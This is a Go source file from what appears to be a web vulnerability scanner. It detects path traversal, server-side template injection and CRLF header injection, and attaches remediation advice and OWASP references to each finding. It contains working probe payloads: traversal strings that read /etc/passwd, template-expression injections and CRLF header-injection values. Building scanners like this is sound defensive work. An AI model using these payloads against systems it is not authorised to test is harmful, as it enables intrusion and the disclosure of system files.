package detect

import (
	"context"
	"crypto/sha256"
	"fmt"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"github.com/ErenYeager1836/provenstrike/internal/finding"
	"github.com/ErenYeager1836/provenstrike/internal/probe"
)

// passwdSig matches a Unix /etc/passwd line (root entry) — the proof that a
// path-traversal payload read a file outside the web root.
var passwdSig = regexp.MustCompile(`root:.*:0:0:`)

// PathTraversal detects local file inclusion / path traversal via a parameter
// that is used to build a filesystem path. It is confirmed only when a
// traversal payload yields /etc/passwd content and a benign filename does not.
type PathTraversal struct{}

func (PathTraversal) Key() string                { return "path-traversal" }
func (PathTraversal) Severity() finding.Severity { return finding.High }
func (PathTraversal) NeedsParams() bool          { return true }

var traversalPayloads = []string{
	"../../../../../../../../etc/passwd",
	"....//....//....//....//....//etc/passwd",
	"..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
	"/etc/passwd",
}

func (d PathTraversal) Run(ctx context.Context, c *probe.Client, t Target) ([]finding.Candidate, error) {
	var out []finding.Candidate
	for _, name := range t.ParamNames() {
		var winner string
		var evID string
		for _, payload := range traversalPayloads {
			ex, err := c.Do(ctx, probe.Request{Method: "GET", URL: withParam(t.URL, name, payload)}, "path-traversal:"+name)
			if err != nil {
				return out, err
			}
			if passwdSig.MatchString(ex.Response.Body) {
				winner = payload
				evID = ex.ID
				break
			}
		}
		if winner == "" {
			continue
		}
		param, pl := name, winner
		cand := finding.Candidate{
			Type: "path-traversal", Title: "Path traversal / local file inclusion via " + param,
			Severity: finding.High, CWE: "CWE-22", OWASP: "A01:2021",
			Asset: hostOf(t.URL), Location: t.URL, Param: param,
			Summary:     fmt.Sprintf("The %q parameter is used to build a file path without sanitisation; a traversal payload returned the contents of /etc/passwd.", param),
			Remediation: "Resolve user input against a fixed base directory and reject any path that escapes it; prefer an allowlist of filenames.",
			References:  []string{"https://owasp.org/www-community/attacks/Path_Traversal"},
			Evidence:    []string{evID},
		}
		cand.Verify = &finding.Recipe{
			Kind: "lfi-passwd-signature",
			Inject: func(string) (string, string, map[string]string, string) {
				return "GET", withParam(t.URL, param, pl), nil, ""
			},
			Trigger: func(_ string, _ int, _ func(string) string, body string) bool {
				return passwdSig.MatchString(body)
			},
			Control: func(string) (string, string, map[string]string, string) {
				// A benign filename must NOT return passwd content.
				return "GET", withParam(t.URL, param, "index.html"), nil, ""
			},
		}
		out = append(out, cand)
	}
	return out, nil
}

// SSTI detects server-side template injection by making the server evaluate a
// distinctive arithmetic expression. It is confirmed only when the product
// appears in the response and the raw expression does not (i.e. it was
// evaluated, not echoed).
type SSTI struct{}

func (SSTI) Key() string                { return "ssti" }
func (SSTI) Severity() finding.Severity { return finding.Critical }
func (SSTI) NeedsParams() bool          { return true }

// templateForms wrap an "A*B" expression in the common template syntaxes.
var templateForms = []string{"{{%s}}", "${%s}", "#{%s}", "{%s}", "<%%= %s %%>"}

func (d SSTI) Run(ctx context.Context, c *probe.Client, t Target) ([]finding.Candidate, error) {
	var out []finding.Candidate
	for _, name := range t.ParamNames() {
		a, b := 73, 97 // product 7081, unlikely to appear by chance
		expr := fmt.Sprintf("%d*%d", a, b)
		product := strconv.Itoa(a * b)
		var winner string
		var evID string
		for _, form := range templateForms {
			payload := fmt.Sprintf(form, expr)
			ex, err := c.Do(ctx, probe.Request{Method: "GET", URL: withParam(t.URL, name, payload)}, "ssti:"+name)
			if err != nil {
				return out, err
			}
			if strings.Contains(ex.Response.Body, product) && !strings.Contains(ex.Response.Body, payload) {
				winner = form
				evID = ex.ID
				break
			}
		}
		if winner == "" {
			continue
		}
		param, form := name, winner
		cand := finding.Candidate{
			Type: "ssti", Title: "Server-side template injection via " + param,
			Severity: finding.Critical, CWE: "CWE-1336", OWASP: "A03:2021",
			Asset: hostOf(t.URL), Location: t.URL, Param: param,
			Summary:     fmt.Sprintf("Input in the %q parameter is evaluated as a server-side template expression (arithmetic was computed), which commonly leads to remote code execution.", param),
			Remediation: "Never render user input as a template. Use logic-less templates or strict sandboxing, and pass user data only as bound values.",
			References:  []string{"https://owasp.org/www-community/attacks/Server_Side_Template_Injection"},
			Evidence:    []string{evID},
		}
		cand.Verify = &finding.Recipe{
			Kind: "ssti-arithmetic-eval",
			Inject: func(marker string) (string, string, map[string]string, string) {
				x, y := markerPair(marker)
				return "GET", withParam(t.URL, param, fmt.Sprintf(form, fmt.Sprintf("%d*%d", x, y))), nil, ""
			},
			Trigger: func(marker string, _ int, _ func(string) string, body string) bool {
				x, y := markerPair(marker)
				prod := strconv.Itoa(x * y)
				raw := fmt.Sprintf(form, fmt.Sprintf("%d*%d", x, y))
				return strings.Contains(body, prod) && !strings.Contains(body, raw)
			},
			Control: func(marker string) (string, string, map[string]string, string) {
				// A plain number must not produce the product of the marker pair.
				return "GET", withParam(t.URL, param, marker), nil, ""
			},
		}
		out = append(out, cand)
	}
	return out, nil
}

// markerPair derives two distinct 3-digit factors from a marker so each replay
// evaluates a different product.
func markerPair(marker string) (int, int) {
	h := sha256.Sum256([]byte(marker))
	a := 100 + int(h[0])<<2%900
	b := 100 + int(h[1])<<2%900
	if a == b {
		b = 100 + (b+37)%900
	}
	return a, b
}

// CRLFInjection detects HTTP response header injection: a parameter reflected
// into the response headers that accepts CRLF, letting an attacker add headers.
type CRLFInjection struct{}

func (CRLFInjection) Key() string                { return "crlf-injection" }
func (CRLFInjection) Severity() finding.Severity { return finding.Medium }
func (CRLFInjection) NeedsParams() bool          { return true }

func (d CRLFInjection) Run(ctx context.Context, c *probe.Client, t Target) ([]finding.Candidate, error) {
	var out []finding.Candidate
	for _, name := range t.ParamNames() {
		const token = "ps7cr1f"
		payload := "x\r\nX-Provenstrike-Inj: " + token
		ex, err := c.Do(ctx, probe.Request{Method: "GET", URL: withParamRaw(t.URL, name, payload)}, "crlf:"+name)
		if err != nil {
			return out, err
		}
		if !strings.EqualFold(ex.Response.Header("X-Provenstrike-Inj"), token) {
			continue
		}
		param := name
		cand := finding.Candidate{
			Type: "crlf-injection", Title: "HTTP response header injection (CRLF) via " + param,
			Severity: finding.Medium, CWE: "CWE-113", OWASP: "A03:2021",
			Asset: hostOf(t.URL), Location: t.URL, Param: param,
			Summary:     fmt.Sprintf("The %q parameter is reflected into the response headers and accepts CR/LF, allowing an attacker to inject headers (and potentially split the response).", param),
			Remediation: "Strip or reject CR and LF in values that reach response headers; use the framework's header API rather than building headers from strings.",
			References:  []string{"https://owasp.org/www-community/attacks/HTTP_Response_Splitting"},
			Evidence:    []string{ex.ID},
		}
		cand.Verify = &finding.Recipe{
			Kind: "crlf-header-injection",
			Inject: func(marker string) (string, string, map[string]string, string) {
				hdr := "X-Ps-" + marker
				return "GET", withParamRaw(t.URL, param, "x\r\n"+hdr+": 1"), nil, ""
			},
			Trigger: func(marker string, _ int, header func(string) string, _ string) bool {
				return header("X-Ps-"+marker) == "1"
			},
			Control: func(marker string) (string, string, map[string]string, string) {
				// Same header name but no CRLF — it must NOT become a real header.
				return "GET", withParam(t.URL, param, "X-Ps-"+marker+": 1"), nil, ""
			},
		}
		out = append(out, cand)
	}
	return out, nil
}

// withParamRaw sets a query parameter without re-encoding the value, so control
// characters survive into the request line for CRLF testing.
func withParamRaw(raw, name, value string) string {
	u, err := url.Parse(raw)
	if err != nil {
		return raw
	}
	q := u.Query()
	q.Del(name)
	enc := q.Encode()
	part := url.QueryEscape(name) + "=" + strings.ReplaceAll(url.QueryEscape(value), "+", "%20")
	if enc == "" {
		u.RawQuery = part
	} else {
		u.RawQuery = enc + "&" + part
	}
	return u.String()
}
